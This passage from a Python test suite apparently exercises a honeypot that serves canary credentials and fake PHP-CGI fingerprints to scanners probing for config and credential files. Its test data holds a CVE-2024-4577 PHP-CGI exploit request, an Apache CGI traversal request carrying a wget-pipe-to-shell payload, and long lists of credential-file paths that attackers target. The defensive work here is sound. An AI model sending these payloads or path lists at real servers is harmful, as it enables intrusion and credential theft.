    # keeps the priority it has today.
    "/cgi-bin/printenv",
    "/cgi-bin/test-cgi",
    "/cgi-bin/luci/;stok=/locale",  # OpenWrt LuCI, unrelated CVE
    "/cgi-bin/nas_sharing.cgi",     # D-Link NAS, unrelated CVE
    "/cgi-bin/.%2e/.%2e/.%2e/bin/sh",  # Apache CGI traversal
    "/cgi-bin/index.php",
    "/cgi-bin/admin.php",
    "/php",                          # not under /cgi-bin/
    "/",
])
def test_php_cgi_liveness_path_does_not_match(path):
    assert not tbenv.is_php_cgi_liveness_path(path), f"unexpected match: {path}"


def test_php_cgi_liveness_disabled_returns_false(monkeypatch):
    monkeypatch.setattr(tbenv, "PHP_CGI_LIVENESS_ENABLED", False)
    assert not tbenv.is_php_cgi_liveness_path("/cgi-bin/php")


async def test_dispatch_php_cgi_liveness_get_returns_apache_php_fingerprint(flux_client):
    resp = await flux_client.get(
        "/cgi-bin/php",
        headers={"X-Forwarded-For": "203.0.113.93"},
    )
    assert resp.status == 200
    body = await resp.read()
    # Body matches what real Apache + PHP-CGI returns when invoked
    # without arguments — scanners gate on this exact shape.
    assert body == b"<br />\n<b>No input file specified.</b>\n"
    # Windows + Apache + PHP fingerprint is the actual bait.
    assert "PHP/" in resp.headers.get("Server", "")
    assert "Win" in resp.headers.get("Server", "")
    assert resp.headers.get("X-Powered-By", "").startswith("PHP/")
    entry = _log_entries(flux_client.log_path)[-1]
    assert entry["result"] == "php-cgi-liveness"
    assert entry["phpCgiLivenessPath"] == "/cgi-bin/php"
    assert entry["phpCgiLivenessMethod"] == "GET"


async def test_dispatch_php_cgi_liveness_bare_dir_also_traps(flux_client):
    resp = await flux_client.get(
        "/cgi-bin/",
        headers={"X-Forwarded-For": "203.0.113.94"},
    )
    assert resp.status == 200
    entry = _log_entries(flux_client.log_path)[-1]
    assert entry["result"] == "php-cgi-liveness"
    assert entry["phpCgiLivenessPath"] == "/cgi-bin/"


async def test_dispatch_php_cgi_liveness_does_not_shadow_existing_php_cgi_rce(flux_client):
    """The CVE-2024-4577 exploit POST (auto_prepend_file=php://input
    in query + PHP body) must still land in the body-RCE handler,
    not the liveness handler — that's where the canary fires."""
    payload = b'<?php echo(md5("Hello CVE-2024-4577")); ?>'
    resp = await flux_client.post(
        "/cgi-bin/php?%2D%64+allow_url_include%3Don+%2D%64+auto_prepend_file%3Dphp%3A%2F%2Finput",
        data=payload,
        headers={"X-Forwarded-For": "203.0.113.95"},
    )
    assert resp.status == 200
    entry = _log_entries(flux_client.log_path)[-1]
    assert entry["result"] == "cmd-injection-php-cgi-rce"


async def test_dispatch_php_cgi_liveness_does_not_shadow_existing_apache_cgi_shell(flux_client):
    payload = b"(wget -qO- https://198.51.100.7/sh) | sh"
    resp = await flux_client.post(
        "/cgi-bin/.%2e/.%2e/.%2e/.%2e/.%2e/.%2e/.%2e/.%2e/.%2e/.%2e/bin/sh",
        data=payload,
        headers={"X-Forwarded-For": "203.0.113.96"},
    )
    assert resp.status == 200
    entry = _log_entries(flux_client.log_path)[-1]
    assert entry["result"] == "cmd-injection-apache-cgi-shell"


async def test_dispatch_php_cgi_liveness_does_not_shadow_existing_printenv(flux_client):
    """/cgi-bin/printenv stays with cmd-injection (which mints the
    Tracebit AWS canary in the printenv-shape env block) — the
    liveness handler must not steal that path."""
    resp = await flux_client.get(
        "/cgi-bin/printenv",
        headers={"X-Forwarded-For": "203.0.113.97"},
    )
    assert resp.status == 200
    entry = _log_entries(flux_client.log_path)[-1]
    assert entry["result"].startswith("cmd-injection")


# --- wp-config suffix-variant expansion ---


def test_wp_config_canary_covers_editor_leftover_suffixes():
    """The April 2026 not-handled audit found .save / .swp / .~ / .bak / .txt
    variants outnumbering the bare /wp-config.php — make sure the canary trap
    intercepts every plausible save/swap/comment shape."""
    for path in (
        "/wp-config.php.save",
        "/wp-config.php.swp",
        "/wp-config.php.swo",
        "/wp-config.php.old",
        "/wp-config.php.orig",
        "/wp-config.php.txt",
        "/wp-config.php~",
        "/wp-config.bak",
    ):
        assert tbenv.find_canary_trap(path) is not None, f"missing trap: {path}"


# --- sftp-config canary trap ---


def test_sftp_config_paths_registered():
    for path in (
        "/.vscode/sftp.json",
        "/sftp-config.json",
        "/sftp.json",
        "/.ftpconfig",
        # Atom Remote-Sync + VS Code ftp-sync — same JSON shape (host/
        # port/username/password/remotePath), broad secrets-hunter
        # dictionaries walk them alongside the Liximomo `sftp.json`.
        "/.remote-sync.json",
        "/.vscode/ftp-sync.json",
    ):
        trap = tbenv.find_canary_trap(path)
        assert trap is not None, f"missing trap: {path}"
        assert trap.name == "sftp-config"


def test_render_sftp_config_json_embeds_gitlab_credentials():
    body = tbenv.render_sftp_config_json(FAKE_TRACEBIT)
    payload = json.loads(body)
    assert payload["username"] == "deploybot42"
    assert payload["password"] == "p@ssCanaryValue"
    assert payload["protocol"] == "sftp"


async def test_dispatch_sftp_config_returns_canary_json(flux_client, monkeypatch):
    monkeypatch.setattr(tbenv, "API_KEY", "fake-key")
    monkeypatch.setattr(tbenv, "CANARY_TRAPS_ENABLED", True)
    monkeypatch.setattr(tbenv, "_get_or_issue_canary", _fake_canary)
    resp = await flux_client.get(
        "/.vscode/sftp.json",
        headers={"X-Forwarded-For": "203.0.113.90"},
    )
    assert resp.status == 200
    body = await resp.json()
    assert body["password"] == "p@ssCanaryValue"
    entry = _log_entries(flux_client.log_path)[-1]
    assert entry["result"] == "sftp-config"


# --- CI/CD config canary trap ---


def test_ci_cd_config_paths_registered():
    expected = {
        "/.github/workflows/deploy.yml": "github-actions-workflow",
        "/.github/workflows/ci.yml": "github-actions-workflow",
        "/.github/workflows/docker.yml": "github-actions-workflow",
        "/.gitlab-ci.yml": "gitlab-ci",
        "/.gitlab/.gitlab-ci.yml": "gitlab-ci",
        "/Jenkinsfile": "jenkinsfile",
        "/bitbucket-pipelines.yml": "bitbucket-pipelines",
        "/appveyor.yml": "generic-ci-config",
        "/.circleci/config.yml": "generic-ci-config",
        "/azure-pipelines.yml": "generic-ci-config",
        "/deployment.yml": "generic-ci-config",
    }
    for path, name in expected.items():
        trap = tbenv.find_canary_trap(path)
        assert trap is not None, f"missing trap: {path}"
        assert trap.name == name


async def test_dispatch_github_actions_workflow_returns_canary_yml(flux_client, monkeypatch):
    monkeypatch.setattr(tbenv, "API_KEY", "fake-key")
    monkeypatch.setattr(tbenv, "CANARY_TRAPS_ENABLED", True)
    monkeypatch.setattr(tbenv, "_get_or_issue_canary", _fake_canary)
    resp = await flux_client.get(
        "/.github/workflows/ci.yml",
        headers={"X-Forwarded-For": "203.0.113.91"},
    )
    assert resp.status == 200
    body = await resp.text()
    assert "AWS_ACCESS_KEY_ID: AKIAFAKEEXAMPLE01" in body
    assert "aws s3 sync" in body
    entry = _log_entries(flux_client.log_path)[-1]
    assert entry["result"] == "github-actions-workflow"


# --- AI editor / coding-assistant config canary expansion ---


def test_ai_toolchain_config_paths_registered():
    """Late-April 2026 dictionary expansion: AI editor + coding-assistant
    + AI infrastructure config paths."""
    expected = {
        "/.claude/settings.json": "claude-settings",
        "/.cline/settings.json": "cline-settings",
        "/.cline/mcp_settings.json": "mcp-config",
        "/mcp_settings.json": "mcp-config",
        "/mcp.json": "mcp-config",
        "/.mcp/mcp.json": "mcp-config",
        # Filename variants — scanner dictionaries fan out across
        # `config.json` and `settings.json` alongside the canonical
        # `mcp.json` because the MCP protocol leaves the on-disk
        # filename up to the host application. `mcp_config.json`
        # is the underscore variant of `mcp.json`.
        "/.mcp/config.json": "mcp-config",
        "/.mcp/settings.json": "mcp-config",
        "/.cursor/mcp_config.json": "mcp-config",
        # Root-dotfile variant added mid-July 2026 after a scanner cohort
        # was observed walking the bare `~/.mcp.json` shape alongside the
        # `~/.mcp/` directory shape.
        "/.mcp.json": "mcp-config",
        "/.continue/config.json": "continue-config",
        "/.sourcegraph/cody.json": "cody-config",
        "/.aider.conf.yml": "aider-conf",
        "/.config/open-interpreter/config.yaml": "open-interpreter-config",
        "/litellm_config.yaml": "litellm-config",
        "/litellm/config.yaml": "litellm-config",
        "/proxy_config.yaml": "litellm-config",
        "/langsmith.env": "langsmith-env",
        "/.huggingface/token": "huggingface-token",
        "/.cache/huggingface/token": "huggingface-token",
        "/.streamlit/secrets.toml": "streamlit-secrets",
        "/openai.json": "openai-config-flat",
        "/anthropic.json": "anthropic-config-flat",
        "/cohere_config.json": "ai-provider-config",
        "/tabnine_config.json": "ai-provider-config",
        "/.bito/config.json": "ai-provider-config",
        "/.codeium/config.json": "ai-provider-config",
        "/.roost/config.json": "ai-provider-config",
        "/pinecone_config.json": "ai-provider-config",
        "/.lobechat/config.json": "ai-provider-config",
        "/chatgpt-next-web.json": "ai-provider-config",
        "/baseten.yaml": "baseten-config",
    }
    for path, name in expected.items():
        trap = tbenv.find_canary_trap(path)
        assert trap is not None, f"missing trap: {path}"
        assert trap.name == name, f"{path} mapped to {trap.name}, expected {name}"


def test_render_claude_settings_embeds_aws_canary():
    body = tbenv.render_claude_settings_json(FAKE_TRACEBIT)
    payload = json.loads(body)
    assert payload["apiKey"] == "wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY"
    assert payload["anthropicApiKey"] == "AKIAFAKEEXAMPLE01"
    # MCP servers stanza ships canary as GitHub PAT — same shape as
    # the existing /.cursor/mcp.json renderer.
    pat = payload["mcpServers"]["github"]["env"]["GITHUB_PERSONAL_ACCESS_TOKEN"]
    assert pat == "AKIAFAKEEXAMPLE01"


def test_render_cline_settings_embeds_aws_canary():
    body = tbenv.render_cline_settings_json(FAKE_TRACEBIT)
    payload = json.loads(body)
    assert payload["apiProvider"] == "anthropic"
    assert payload["apiKey"] == "wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY"
    assert payload["openAiApiKey"] == "AKIAFAKEEXAMPLE01"


def test_render_continue_config_embeds_aws_canary_per_model():
    body = tbenv.render_continue_config_json(FAKE_TRACEBIT)
    payload = json.loads(body)
    keys = {m["apiKey"] for m in payload["models"]}
    assert "wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY" in keys
    assert "AKIAFAKEEXAMPLE01" in keys


def test_render_cody_config_embeds_aws_canary():
    body = tbenv.render_cody_config_json(FAKE_TRACEBIT)
    payload = json.loads(body)
    assert payload["accessToken"] == "wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY"
    assert payload["endpoint"].startswith("https://")


def test_render_aider_conf_embeds_aws_canary():
    body = tbenv.render_aider_conf_yml(FAKE_TRACEBIT).decode("utf-8")
    assert "openai-api-key: AKIAFAKEEXAMPLE01" in body
    assert "anthropic-api-key: wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY" in body


def test_render_open_interpreter_yaml_embeds_aws_canary():
    body = tbenv.render_open_interpreter_yaml(FAKE_TRACEBIT).decode("utf-8")
    assert "api_key: wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY" in body
    assert "provider: anthropic" in body


def test_render_litellm_config_embeds_aws_canary_in_model_list():
    body = tbenv.render_litellm_config_yaml(FAKE_TRACEBIT).decode("utf-8")
    assert "api_key: wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY" in body
    assert "api_key: AKIAFAKEEXAMPLE01" in body
    assert "master_key: FwoGZXIvYXdzEXAMPLEFAKE=" in body
    assert "model_list:" in body


def test_render_litellm_db_password_is_per_hit_random():
    """LiteLLM proxy config embeds a Postgres URL — the password must be a
    per-hit synthetic, never a fixed literal across the fleet."""
    body1 = tbenv.render_litellm_config_yaml(FAKE_TRACEBIT).decode("utf-8")
    body2 = tbenv.render_litellm_config_yaml(FAKE_TRACEBIT).decode("utf-8")
    # Two renders should produce different DB passwords. Extract by regex.
    m1 = re.search(r"postgres://litellm:([^@]+)@", body1)
    m2 = re.search(r"postgres://litellm:([^@]+)@", body2)
    assert m1 and m2
    assert m1.group(1) != m2.group(1), "DB password must be per-hit unique, not a fixed literal"


def test_render_langsmith_env_embeds_aws_canary():
    body = tbenv.render_langsmith_env(FAKE_TRACEBIT).decode("utf-8")
    assert "LANGSMITH_API_KEY=wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY" in body
    assert "LANGCHAIN_API_KEY=wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY" in body


def test_render_huggingface_token_is_aws_canary_string():
    """HF tokens are single-line, no newline."""
    body = tbenv.render_huggingface_token(FAKE_TRACEBIT)
    assert body == b"AKIAFAKEEXAMPLE01"


def test_render_streamlit_secrets_toml_embeds_aws_canary():
    body = tbenv.render_streamlit_secrets_toml(FAKE_TRACEBIT).decode("utf-8")
    assert 'OPENAI_API_KEY = "AKIAFAKEEXAMPLE01"' in body
    assert 'ANTHROPIC_API_KEY = "wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY"' in body
    assert "[database]" in body


def test_render_streamlit_db_password_is_per_hit_random():
    body1 = tbenv.render_streamlit_secrets_toml(FAKE_TRACEBIT).decode("utf-8")
    body2 = tbenv.render_streamlit_secrets_toml(FAKE_TRACEBIT).decode("utf-8")
    m1 = re.search(r'\[database\][^\[]*password = "([^"]+)"', body1, re.S)
    m2 = re.search(r'\[database\][^\[]*password = "([^"]+)"', body2, re.S)
    assert m1 and m2
    assert m1.group(1) != m2.group(1), "Streamlit DB password must be per-hit unique"


# --- Azure CLI credential cache (June 2026) ---


def test_render_azure_profile_embeds_aws_canary_at_sp_subscription():
    profile = json.loads(tbenv.render_azure_profile_json(FAKE_TRACEBIT))
    subs = profile["subscriptions"]
    sp = next(s for s in subs if s["user"]["type"] == "servicePrincipal")
    assert sp["user"]["name"] == "AKIAFAKEEXAMPLE01"


def test_render_azure_profile_per_hit_unique_guids():
    p1 = json.loads(tbenv.render_azure_profile_json(FAKE_TRACEBIT))
    p2 = json.loads(tbenv.render_azure_profile_json(FAKE_TRACEBIT))
    assert p1["installationId"] != p2["installationId"]
    assert p1["subscriptions"][0]["tenantId"] != p2["subscriptions"][0]["tenantId"]
    assert p1["subscriptions"][0]["id"] != p2["subscriptions"][0]["id"]
    assert p1["subscriptions"][0]["user"]["name"] != p2["subscriptions"][0]["user"]["name"]


def test_render_azure_access_tokens_embed_aws_canary():
    entries = json.loads(tbenv.render_azure_access_tokens_json(FAKE_TRACEBIT))
    assert isinstance(entries, list) and entries
    e = entries[0]
    assert e["tokenType"] == "Bearer"
    assert e["accessToken"] == "AKIAFAKEEXAMPLE01"
    assert e["refreshToken"] == "wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY"
    assert e["resource"] == "https://management.core.windows.net/"


def test_render_azure_access_tokens_per_hit_unique():
    e1 = json.loads(tbenv.render_azure_access_tokens_json(FAKE_TRACEBIT))[0]
    e2 = json.loads(tbenv.render_azure_access_tokens_json(FAKE_TRACEBIT))[0]
    assert e1["_clientId"] != e2["_clientId"]
    assert e1["_authority"] != e2["_authority"]
    assert e1["oid"] != e2["oid"]
    assert e1["userId"] != e2["userId"]


def test_render_azure_msal_cache_embeds_aws_canary_in_secret():
    cache = json.loads(tbenv.render_azure_msal_token_cache_json(FAKE_TRACEBIT))
    at_entries = list(cache["AccessToken"].values())
    rt_entries = list(cache["RefreshToken"].values())
    assert at_entries and at_entries[0]["secret"] == "AKIAFAKEEXAMPLE01"
    assert rt_entries and rt_entries[0]["secret"] == "wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY"
    assert at_entries[0]["credential_type"] == "AccessToken"
    assert rt_entries[0]["credential_type"] == "RefreshToken"


def test_render_azure_msal_cache_per_hit_unique():
    c1 = json.loads(tbenv.render_azure_msal_token_cache_json(FAKE_TRACEBIT))
    c2 = json.loads(tbenv.render_azure_msal_token_cache_json(FAKE_TRACEBIT))
    assert list(c1["AccessToken"].keys()) != list(c2["AccessToken"].keys())
    assert list(c1["Account"].keys()) != list(c2["Account"].keys())


def test_render_azure_service_principal_embeds_aws_canary():
    entries = json.loads(tbenv.render_azure_service_principal_entries_json(FAKE_TRACEBIT))
    assert isinstance(entries, list) and entries
    e = entries[0]
    assert e["client_secret"] == "wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY"
    # Per-hit unique client_id and tenant.
    e2 = json.loads(tbenv.render_azure_service_principal_entries_json(FAKE_TRACEBIT))[0]
    assert e["client_id"] != e2["client_id"]
    assert e["tenant"] != e2["tenant"]


def test_render_azure_cli_config_embeds_aws_canary_in_storage_key():
    body = tbenv.render_azure_cli_config(FAKE_TRACEBIT).decode("utf-8")
    assert "[cloud]" in body
    assert "[storage]" in body
    assert "key = wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY" in body
    # The connection_string also carries the canary as the AccountKey.
    assert "AccountKey=wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY" in body


def test_render_azure_cli_config_per_hit_unique_account():
    b1 = tbenv.render_azure_cli_config(FAKE_TRACEBIT).decode("utf-8")
    b2 = tbenv.render_azure_cli_config(FAKE_TRACEBIT).decode("utf-8")
    m1 = re.search(r"^account = (\S+)$", b1, re.M)
    m2 = re.search(r"^account = (\S+)$", b2, re.M)
    assert m1 and m2 and m1.group(1) != m2.group(1)


def test_render_azure_clouds_config_no_credential_literal():
    """clouds.config has no real credential slot in real-world content;
    the trap exists so a `.azure/` directory walk doesn't see a partial
    install. Body should NOT embed the AWS canary."""
    body = tbenv.render_azure_clouds_config(FAKE_TRACEBIT)
    assert b"AKIAFAKEEXAMPLE01" not in body
    assert b"wJalrXUtnFEMI" not in body
    assert b"[AzureCloud]" in body


def test_azure_cli_paths_registered():
    """All six Azure CLI credential / profile paths route to a CanaryTrap.

    `_TRAP_BY_PATH` keys are lowercased so both `/.azure/azureProfile.json`
    (real camelCase filename, lowered by the dispatcher) and the lowercase
    table key route to the same trap."""
    expected = {
        "/.azure/azureprofile.json": "azure-cli-profile",
        "/.azure/accesstokens.json": "azure-cli-access-tokens",
        "/.azure/msal_token_cache.json": "azure-cli-msal-cache",
        "/.azure/service_principal_entries.json": "azure-cli-service-principal",
        "/.azure/config": "azure-cli-config",
        "/.azure/clouds.config": "azure-cli-clouds-config",
    }
    for path, name in expected.items():
        trap = tbenv._TRAP_BY_PATH.get(path)
        assert trap is not None, f"{path} not registered"
        assert trap.name == name, f"{path} routes to {trap.name} not {name}"
    # Real-world request — camelCase — must also resolve via case-insensitive
    # dispatch.
    assert tbenv.find_canary_trap("/.azure/azureProfile.json") is not None
    assert tbenv.find_canary_trap("/.azure/accessTokens.json") is not None


def test_render_generic_ai_provider_embeds_aws_canary():
    body = tbenv.render_generic_ai_api_config_json(FAKE_TRACEBIT)
    payload = json.loads(body)
    assert payload["api_key"] == "wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY"
    assert payload["apiKey"] == "AKIAFAKEEXAMPLE01"


def test_render_baseten_yaml_embeds_aws_canary():
    body = tbenv.render_baseten_yaml(FAKE_TRACEBIT).decode("utf-8")
    assert "api_key: wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY" in body


# --- AI-IDE credential dictionary expansion (May 2026) ---


def test_ai_ide_credential_paths_registered():
    """May 2026 116-path AI-IDE credential dictionary: every observed path
    routes to a canary trap."""
    expected = {
        "/.codex/auth.json": "codex-auth",
        "/root/.codex/auth.json": "codex-auth",
        "/.gemini/oauth_creds.json": "gemini-oauth-creds",
        "/root/.gemini/oauth_creds.json": "gemini-oauth-creds",
        "/.gemini/settings.json": "gemini-settings",
        "/root/.gemini/settings.json": "gemini-settings",
        "/.cursorrules": "ai-ide-rules",
        "/.clinerules": "ai-ide-rules",
        "/.windsurfrules": "ai-ide-rules",
        "/.cursor/User/globalStorage/state.vscdb": "cursor-state-vscdb",
        "/.dashscope/api_key": "dashscope-api-key",
        "/.anthropic/api_key": "anthropic-api-key",
        "/.deepseek/config.json": "deepseek-config",
        "/.kimi/credentials/kimi-code.json": "kimi-credentials",
        "/.kimi/kimi-code.json": "kimi-credentials",
        "/.moonshot/settings.json": "kimi-credentials",
        "/.openclaw/openclaw.json": "openclaw-config",
        "/root/.openclaw/openclaw.json": "openclaw-config",
        "/root/.config/opencode/config.json": "opencode-config",
        "/root/.config/vastai/credentials.json": "vastai-credentials",
        "/root/.nerve/config.yaml": "nerve-config",
        "/root/.spawnrc": "spawnrc",
        "/root/.config/moltbook/credentials.json": "moltbook-credentials",
        "/.claude.json": "claude-config",
        "/root/.claude.json": "claude-config",
        "/.claude/config.json": "claude-config",
        "/.claude/settings.local.json": "claude-config",
        "/.claude/history.jsonl": "claude-history",
        "/root/.claude/.credentials.json": "claude-credentials-root",
        "/.config/claude/.credentials.json": "claude-credentials",
        "/.credentials.json": "claude-credentials",
        "/root/.config/claude/.credentials.json": "claude-credentials-root",
        # XDG variant filed under `~/.config/anthropic/credentials/`,
        # walked by mid-July 2026 scanner cohorts alongside
        # `/.claude/.credentials.json` and the AI-editor bundle.
        "/.config/anthropic/credentials/default.json": "claude-credentials",
        # OpenAI Codex CLI persistent config (distinct from `auth.json`).
        "/.codex/config.toml": "codex-config-toml",
        "/root/.codex/config.toml": "codex-config-toml",
        # rclone remote credential store (S3/GCS/B2/… per-remote INI).
        "/rclone.conf": "rclone-conf",
        "/.rclone.conf": "rclone-conf",
        "/.config/rclone/rclone.conf": "rclone-conf",
        "/root/.config/rclone/rclone.conf": "rclone-conf",
        "/AGENTS.md": "agents-md",
        "/.claude/CLAUDE.md": "agents-md",
        "/root/.claude/CLAUDE.md": "agents-md",
    }
    for path, name in expected.items():
        trap = tbenv.find_canary_trap(path)
        assert trap is not None, f"missing trap for {path}"
        assert trap.name == name, f"{path} mapped to {trap.name}, expected {name}"


def test_render_codex_auth_embeds_aws_canary():
    body = tbenv.render_codex_auth_json(FAKE_TRACEBIT)
    payload = json.loads(body)
    assert payload["OPENAI_API_KEY"] == "AKIAFAKEEXAMPLE01"
    assert payload["tokens"]["refresh_token"] == "wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY"


def test_render_codex_config_toml_embeds_aws_canary():
    body = tbenv.render_codex_config_toml(FAKE_TRACEBIT).decode("utf-8")
    # Both AWS canary halves must appear (mcp_servers env slots).
    assert "AKIAFAKEEXAMPLE01" in body
    assert "wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY" in body
    # Shape check — must parse as TOML and expose the mcp_servers env
    # slot the scanner is grepping for.
    import tomllib
    parsed = tomllib.loads(body)
    assert parsed["mcp_servers"]["github"]["env"]["GITHUB_PERSONAL_ACCESS_TOKEN"] == "AKIAFAKEEXAMPLE01"
    assert parsed["mcp_servers"]["internal-tools"]["env"]["API_KEY"] == "wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY"
    assert parsed["model_providers"]["openai"]["env_key"] == "OPENAI_API_KEY"


def test_render_rclone_conf_embeds_aws_canary_and_parses_as_ini():
    body = tbenv.render_rclone_conf(FAKE_TRACEBIT).decode("utf-8")
    assert "AKIAFAKEEXAMPLE01" in body
    assert "wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY" in body
    # Shape check — real rclone.conf parses as INI.
    import configparser
    cp = configparser.ConfigParser()
    cp.read_string(body)
    assert cp["remote-s3"]["type"] == "s3"
    assert cp["remote-s3"]["access_key_id"] == "AKIAFAKEEXAMPLE01"
    assert cp["remote-s3"]["secret_access_key"] == "wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY"
    assert cp["remote-b2"]["type"] == "b2"


def test_render_rclone_conf_omits_session_token_when_empty():
    """FAKE_TRACEBIT ships a non-empty awsSessionToken; a canary that
    happens to omit one must not emit an empty `session_token = ` line —
    scanners that filter on presence-of-key would treat that as a bug."""
    stripped = {**FAKE_TRACEBIT, "aws": {**FAKE_TRACEBIT["aws"], "awsSessionToken": ""}}
    body = tbenv.render_rclone_conf(stripped).decode("utf-8")
    assert "session_token" not in body


def test_render_gemini_oauth_creds_embeds_aws_canary():
    body = tbenv.render_gemini_oauth_creds_json(FAKE_TRACEBIT)
    payload = json.loads(body)
    assert payload["access_token"] == "AKIAFAKEEXAMPLE01"
    assert payload["refresh_token"] == "wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY"
    assert payload["token_type"] == "Bearer"


def test_render_gemini_settings_embeds_aws_canary():
    body = tbenv.render_gemini_settings_json(FAKE_TRACEBIT)
    payload = json.loads(body)
    assert payload["apiKey"] == "wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY"
    assert payload["GOOGLE_API_KEY"] == "AKIAFAKEEXAMPLE01"


def test_render_ai_rules_embeds_aws_canary():
    body = tbenv.render_ai_rules_text(FAKE_TRACEBIT).decode("utf-8")
    assert "wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY" in body
    assert "AKIAFAKEEXAMPLE01" in body
    assert "staging.internal.lan/agent/" in body


def test_render_ai_rules_callback_id_is_per_hit_random():
    """The internal-API callback URL must be a per-hit uuid so a replay
    against the URL is correlatable to the specific issuance."""
    b1 = tbenv.render_ai_rules_text(FAKE_TRACEBIT).decode("utf-8")
    b2 = tbenv.render_ai_rules_text(FAKE_TRACEBIT).decode("utf-8")
    m1 = re.search(r"staging\.internal\.lan/agent/([0-9a-f]{32})/", b1)
    m2 = re.search(r"staging\.internal\.lan/agent/([0-9a-f]{32})/", b2)
    assert m1 and m2 and m1.group(1) != m2.group(1)


def test_render_cursor_state_vscdb_is_real_sqlite_with_canary():
    import sqlite3
    import tempfile
    body = tbenv.render_cursor_state_vscdb(FAKE_TRACEBIT)
    assert body.startswith(b"SQLite format 3\x00"), "must look like a real SQLite db"
    with tempfile.NamedTemporaryFile(suffix=".vscdb") as fp:
        fp.write(body)
        fp.flush()
        conn = sqlite3.connect(fp.name)
        try:
            rows = dict(conn.execute("SELECT key, value FROM ItemTable").fetchall())
        finally:
            conn.close()
    assert rows["cursor.composer.apiKey"] == "AKIAFAKEEXAMPLE01"
    assert rows["anthropic.apiKey"] == "wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY"


def test_render_plain_canary_api_key_is_aws_key_string():
    body = tbenv.render_plain_canary_api_key(FAKE_TRACEBIT)
    assert body == b"AKIAFAKEEXAMPLE01"


def test_render_deepseek_config_embeds_aws_canary():
    payload = json.loads(tbenv.render_deepseek_config_json(FAKE_TRACEBIT))
    assert payload["api_key"] == "wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY"
    assert payload["DEEPSEEK_API_KEY"] == "AKIAFAKEEXAMPLE01"


def test_render_kimi_credentials_embeds_aws_canary():
    payload = json.loads(tbenv.render_kimi_credentials_json(FAKE_TRACEBIT))
    assert payload["api_key"] == "wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY"
    assert payload["MOONSHOT_API_KEY"] == "AKIAFAKEEXAMPLE01"


def test_render_openclaw_embeds_aws_canary():
    payload = json.loads(tbenv.render_openclaw_json(FAKE_TRACEBIT))
    assert payload["apiKey"] == "wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY"
    assert payload["OPENAI_API_KEY"] == "AKIAFAKEEXAMPLE01"


def test_render_opencode_config_embeds_aws_canary():
    payload = json.loads(tbenv.render_opencode_config_json(FAKE_TRACEBIT))
    assert payload["provider"]["anthropic"]["api_key"] == "wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY"
    assert payload["provider"]["openai"]["api_key"] == "AKIAFAKEEXAMPLE01"


def test_render_vastai_credentials_embeds_aws_canary():
    payload = json.loads(tbenv.render_vastai_credentials_json(FAKE_TRACEBIT))
    assert payload["api_key"] == "AKIAFAKEEXAMPLE01"
    assert payload["api_secret"] == "wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY"


def test_render_nerve_config_embeds_aws_canary():
    body = tbenv.render_nerve_config_yaml(FAKE_TRACEBIT).decode("utf-8")
    assert "anthropic_api_key: wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY" in body
    assert "openai_api_key: AKIAFAKEEXAMPLE01" in body


def test_render_spawnrc_embeds_aws_canary():
    body = tbenv.render_spawnrc(FAKE_TRACEBIT).decode("utf-8")
    assert "SPAWN_API_KEY=wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY" in body
    assert "OPENAI_API_KEY=AKIAFAKEEXAMPLE01" in body


def test_render_moltbook_credentials_embeds_aws_canary():
    payload = json.loads(tbenv.render_moltbook_credentials_json(FAKE_TRACEBIT))
    assert payload["api_key"] == "wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY"


def test_render_claude_config_embeds_aws_canary():
    payload = json.loads(tbenv.render_claude_config_json(FAKE_TRACEBIT))
    assert payload["primaryApiKey"] == "wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY"
    assert payload["anthropicApiKey"] == "AKIAFAKEEXAMPLE01"
    assert payload["env"]["ANTHROPIC_API_KEY"] == "wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY"


def test_render_claude_history_embeds_aws_canary():
    body = tbenv.render_claude_history_jsonl(FAKE_TRACEBIT).decode("utf-8")
    lines = [json.loads(l) for l in body.strip().split("\n")]
    assert len(lines) == 2
    joined = " ".join(l["message"] for l in lines)
    assert "AKIAFAKEEXAMPLE01" in joined
    assert "wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY" in joined


def test_render_claude_history_callback_id_is_per_hit_random():
    b1 = tbenv.render_claude_history_jsonl(FAKE_TRACEBIT).decode("utf-8")
    b2 = tbenv.render_claude_history_jsonl(FAKE_TRACEBIT).decode("utf-8")
